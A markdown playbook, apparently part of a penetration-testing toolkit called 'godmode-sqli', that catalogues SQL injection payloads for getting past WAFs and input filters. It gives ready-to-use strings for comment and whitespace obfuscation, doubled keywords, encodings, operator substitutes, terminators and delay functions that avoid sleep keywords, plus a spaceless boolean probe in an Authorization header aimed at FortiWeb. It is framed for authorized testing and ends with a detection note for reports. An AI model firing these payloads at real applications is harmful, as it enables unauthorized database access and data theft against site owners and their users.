# SQLi WAF / Filter Bypass Playbook — `godmode-sqli`

Each technique is paired with the defense it defeats and what it leaves in logs. Authorized testing only. **Fingerprint the WAF first** (`wafw00f`), then craft — don't spray a generic list.

---

## 1. Whitespace removal / keyword spacing

| Defeats | Technique |
|---|---|
| regex expecting ` ` between keywords | `UNION/**/SELECT`, `UNION(SELECT(1))`, `UNION%0aSELECT`, `UNION%A0SELECT` |
| | `/**/`, `/*!*/`, `+`, `%09 %0a %0b %0c %0d %a0`, parentheses `(1)=(1)` |

```sql
'/**/OR/**/1=1-- -
'%0bOR%0b1=1-- -
'UNION(SELECT(username)FROM(users))-- -
```

## 2. Inline / versioned comments (MySQL)

```sql
'/*!50000UNION*//*!50000SELECT*/1,2-- -     -- versioned comment executes in MySQL
'UN/**/ION SE/**/LECT 1-- -
```

## 3. Keyword-strip resilience (one-pass filters)

```sql
'UNIOUNIONN SELSELECTECT 1-- -      -- if the WAF removes one "UNION"/"SELECT", the inner survives
'ununionion selselectect 1-- -
```

## 4. Case & encoding

```sql
'UnIoN sElEcT 1-- -                 -- case toggle
%27%20OR%201=1                      -- URL-encode
%2527 ...                           -- double URL-encode (proxy decodes twice)
0x61646d696e                        -- hex literal instead of 'admin'
CHAR(97,100,109,105,110)            -- char-build string (MySQL/MSSQL)
CHR(97)||CHR(100)                   -- Oracle/Postgres
'; EXEC('SEL'+'ECT 1')              -- MSSQL dynamic concat
```

## 5. Logical / operator equivalents

```sql
' OR 1=1            -> ' OR 2>1 / ' OR 'a'='a' / ' OR 1 LIKE 1 / ' OR 1 BETWEEN 0 AND 2
' AND               -> ' && / %26%26
whitespace          -> ' OR(1)=(1)
= blocked           -> ' OR 1 LIKE 1 / ' OR 1 REGEXP 1 / ' OR 1 IN (1)
```

## 6. Comment / terminator variants

```sql
-- -        #        %23        /*        ;%00        `null byte`
' OR 1=1-- -      ' OR 1=1#      ' OR 1=1/*      ' OR '1'='1
```

## 7. Transport and WAF-parser bypasses (canonical copy in `godmode-waf-bypass`)

JSON-in-SQL expressions (Team82), sqlmap tamper selection, chunked and HTTP/2 transport, request-body inspection
limits (oversize/padding), multipart and charset confusion, parameter pollution and origin-IP discovery are kept in
one place: [`godmode-waf-bypass/bypasses.md`](../godmode-waf-bypass/bypasses.md) and its arsenal. They apply to
SQLi unchanged; this file keeps only SQL-syntax techniques.

## 8. Timing when `SLEEP` / `WAITFOR` / `pg_sleep` are blocked

| Defeats | Technique |
|---|---|
| keyword rules on delay functions | heavy computation instead of sleep: MySQL `BENCHMARK(5000000,MD5(1))`, PostgreSQL `generate_series` count, SQLite recursive CTE (arsenal.md section 2) |
| any timing rule, or jitter | single-packet pair ordering (Burp single-packet attack / Turbo Intruder): about 200 µs differences detectable (Kettle, PortSwigger, 2024-08-07) |
| no page diff and no timing | conditional-error oracle per DBMS (arsenal.md section 4) |

## 9. Restricted-charset sinks (headers, tokens, fixed-width scanners)

```text
/**/ in place of spaces where the sink stops at whitespace (FortiWeb read the token with sscanf "%128s")
Authorization: Bearer AAAAAA'or'1'='1          # boolean probe with no spaces (200 vs 401), watchTowr 2025-07-11
```
Keep the payload under the sink's length cap (128 chars there). Quote-free forms: hex literals `0x61646d696e`,
`CHAR(...)`, `CHR(...)||CHR(...)` (section 4).

## Detection note (for the report)
Each bypass leaves tells: comment/encoding density, repeated near-identical requests (blind), `information_schema` access from the app account, origin-direct traffic skipping the WAF, and timing spikes. Tie the chosen bypass to what the client's WAF/monitoring did or didn't catch — the bypass working silently *is* the finding.
